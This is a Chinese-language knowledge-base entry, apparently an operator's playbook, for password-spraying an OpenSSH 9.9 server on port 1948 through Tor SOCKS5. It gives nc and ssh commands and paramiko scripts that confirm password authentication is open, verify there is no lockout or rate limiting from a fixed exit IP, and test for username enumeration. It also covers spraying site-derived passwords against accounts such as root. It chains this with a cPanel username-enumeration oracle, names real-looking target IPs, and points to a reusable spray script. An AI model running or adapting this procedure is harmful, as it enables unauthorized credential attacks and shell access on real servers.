# OpenSSH 9.9 非标端口：口令认证开放 + 零失败锁定/零限速 + 零用户枚举位

## 一句话结论
该端口是一个**可长期复用、无封禁风险的在线口令验证面**；但 SSH 层不给账号清单，
必须先由同主机其它暴露面（cPanel cpdavd Basic 403/401 oracle，见 kb#27211）拿到系统账号名，
两者组合才构成"对已知存在账号的持续口令验证能力"。

## 前置条件
- 目标 SSH 端口 TCP 可达（本例 1948/tcp）。**本机 IPv4 直连该端口被丢包**，必须经 SOCKS5（本例 Tor 127.0.0.1:19050）出网。
- python3 + paramiko（实测 5.1.0），或系统 ssh 8.x。
- 已知/可枚举的系统账号名（root / operator / cpanel / mysql / named / dovecot 之类；来源见上文）。
- 无需任何初始凭据。**不要**使用会封非标端口的 HTTP/SOCKS 代理（会把"环境不通"误判成"有防护"）。

## 步骤 0：通道与服务身份（每批复验，喷前喷后各一次）
```bash
P=1948; IP=<TARGET_IP>; S=<SOCKS5>        # 例 S=127.0.0.1:19050
nc -X 5 -x $S -w 25 $IP $P                # 期望首行：SSH-2.0-OpenSSH_9.9
ssh-keyscan -p $P -t ed25519 $IP 2>/dev/null   # 记录 host key 指纹
```
- 判据：banner 稳定回 `SSH-2.0-OpenSSH_<ver>`，host key 指纹整批一致。
- **服务替换排除**：banner 或 host key 在验证前后发生变化 ⇒ 全部结果作废（可能是蜜罐/中间设备/重启重装）。

## 步骤 1：口令认证是否开放（不发口令，1 发）
```bash
ssh -vv -p $P \
  -o PreferredAuthentications=none -o PubkeyAuthentication=no \
  -o ProxyCommand="nc -X 5 -x $S %h %p" \
  root@$IP true 2>&1 | grep -E 'Server host key|Authentications that can continue'
```
或 paramiko：
```python
import paramiko
t = paramiko.Transport(__import__('socket').create_connection((IP, P), 8)); t.start_client(timeout=10)
try:
    t.auth_none('root')
except paramiko.BadAuthenticationType as e:
    print(e.allowed_types)      # 期望含 'password'
```
- 期望：`Authentications that can continue: ...,password` / `allowed_types` 含 `password`。
- 只有 `publickey`（或 `publickey,gssapi-*`）⇒ 口令面关闭（prohibit-password），收口。

## 步骤 2：零失败锁定 / 零速率限制（决定性判据）
关键：**固定同一个 SOCKS5 用户名**（= 固定出口 IP），否则换出口会让"同 IP 连击"失去意义。
```python
# 每连接 ≤4 发（OpenSSH MaxAuthTries=6，超了会被断连——那是协议行为，不是锁定）
for i in range(5):
    s = socket.create_connection((IP, P), 15)             # 或经 SOCKS5 建 socket
    t = paramiko.Transport(s); t.start_client(timeout=20)
    try:
        t.auth_password(USER, WRONG_PW, fallback=False)   # fallback=False 必须
    except paramiko.AuthenticationException as e:
        print(i, 'AUTH_FAIL', e)                          # 期望：Authentication failed.
    except paramiko.BadAuthenticationType as e:
        print(i, 'BAD_AUTH_TYPE', e.allowed_types)
    finally:
        t.close()
```
- 判定成立：连续 5 发全部为**普通** `AuthenticationException("Authentication failed.")`，
  无 `Too many authentication failures`、无 disconnect、无 `denied after N`、无 fail2ban/DenyHosts 文案、
  无逐发递增的退避延迟（本例 17.16 / 17.01 / 7.11 / 6.44 / 18.75s，抖动态）。
- 同时记录每发实际出口 IP（同一 SOCKS5 用户名前 4 发应恒定，本例恒 204.8.96.107）——写进证据。
- 补充证据：同一账号历史上已连打 40 发错口令仍零封禁。

## 步骤 3：SSH 层是否有用户枚举位
```text
auth_none(存在账号)  -> allowed = publickey,gssapi-keyex,gssapi-with-mic,password
auth_none(随机账号)  -> allowed = publickey,gssapi-keyex,gssapi-with-mic,password   # 完全相同
auth_password(存在账号, 错口令) -> "Authentication failed."
auth_password(不存在账号, 错口令) -> "Authentication failed."                        # 完全相同
```
- 判定：allowed 列表与失败文案**逐字节相同** ⇒ SSH 层无账号枚举位。
- 反例（若出现分叉）：存在账号 allowed 含 password、不存在账号只含 publickey，或文案不同 ⇒ 该层自带 oracle，可直接用。

## 步骤 4：有界口令验证（可选，需自我约束）
- 组合：`已确认存在的账号清单` × `站点派生口令族`（公司名/域名/年份/`!`/`@` 变体等），
  本例 7 账号 × 7 候选 = 54 发，全部 `AUTH_FAIL`、零锁定。
- **口径**：这是**有界候选未命中**，不能表述为"口令不存在"。命中即停，root 类高权限账号设硬上限（本例 40 发）。
- 证明"口令真的被提交"：askpass 日志长度/哈希一致（本例 len=17 sha=5068f01e907e），避免"根本没发出去"的假阴性。

## 判据汇总
| 观测 | 结论 |
|---|---|
| banner 稳定 + host key 一致 | 服务身份可靠，可作基线 |
| allowed 含 `password` | 口令认证开放（非 prohibit-password） |
| 同出口 5 连发错口令 → 5 次 `Authentication failed.` | 无按源 IP 的失败锁定/限速 |
| 存在/不存在账号的 allowed 与文案逐字相同 | SSH 层无枚举位 |
| 出现 `Too many authentication failures` | 是 MaxAuthTries 协议断连，非锁定，需每连接 ≤4 发重测 |

## 失败原因 / 常见假阴性
1. **直连被丢包**：目标对该端口对扫描来源 DROP，直连全 CONN_ERR → 必须换 SOCKS5/Tor 通道，并先用 `nc` 拿到 banner 自证通道可用。
2. **代理封非标端口**：HTTP 代理常只放行 80/443，CONNECT 假成功也会骗人；判据只认能读到 `SSH-2.0-` 明文。
3. **换出口污染锁定判据**：不固定 SOCKS5 用户名时每发换 IP，"连发 N 发无锁定"证明力为零。
4. **把协议断连当封禁**：单连接超 MaxAuthTries 会直接被断开，重连即可，不代表目标有锁定。
5. **服务替换**：喷后 banner/host key 变化 ⇒ 结果全部作废，重做步骤 0。
6. **paramiko 回退污染**：`auth_password(..., fallback=False)`，否则可能回退到键盘交互等其他方式。

## 影响与组合链
- 单点：无限速、无锁定的在线口令验证面（口令一旦命中即得系统 shell）。
- 组合：同主机 cPanel cpdavd `:2091`（或 `:2078`）Basic 403/401 二分 oracle 可在**零凭据**下枚举系统账号（见 kb#27211）→ 账号清单 × 本端口零锁定 → 对已存在账号的持续在线口令验证。
- 该主机通常还并挂 cPanel 2083/2087、MariaDB 3306、Web 支付面板，SSH 一旦进入即覆盖全部。

## 证伪条件（出现任一即推翻本结论）
- (a) 同一出口后续出现锁定/封禁文案（`Too many authentication failures`、`denied after N`、连接被拒）⇒ 零锁定被推翻。
- (b) 存在与不存在账号的 auth_none 出现 allowed 或文案分叉 ⇒ 无枚举位被推翻（但此时反而多了一个 oracle）。
- (c) 喷后 banner / host key 变化 ⇒ 服务替换，全部结果作废。

## 与既有条目的关系（去重说明）
- **kb#1199**（`openssh-public22-no-lockout-unlimited-credential-validation`）：同族方法论（零锁定在线口令验证面），但目标、端口、版本、通道全不同——
  那条是 152.53.165.53:22 / OpenSSH 9.2p1 / 直连 / 带吞吐标定（0.33→1.3 req/s 线性）；本条是 OpenSSH 9.9 / 1948 / 仅 SOCKS5 可达 / 重点是"零锁定 + 零枚举位 + 与 cpdavd 账号清单组合"。
  脚本可直接复用那条的 `spray2.py`，把 `--port 22` 改成 1948、并给 socket 套上 SOCKS5。
- **kb#27211**（cPanel cpdavd 2091 Basic 403/401 用户名枚举）：本条的账号清单来源，二者组合才构成完整攻击面。
- 不是 kb#401（banner 抖动分类方法论），不是 kb#188（regreSSHion CVE-2024-6387）。

## 纪律
未取得任何会话、未命中任何口令、未写文件、未横向。高权限账号设硬上限，命中即停，只做有界候选。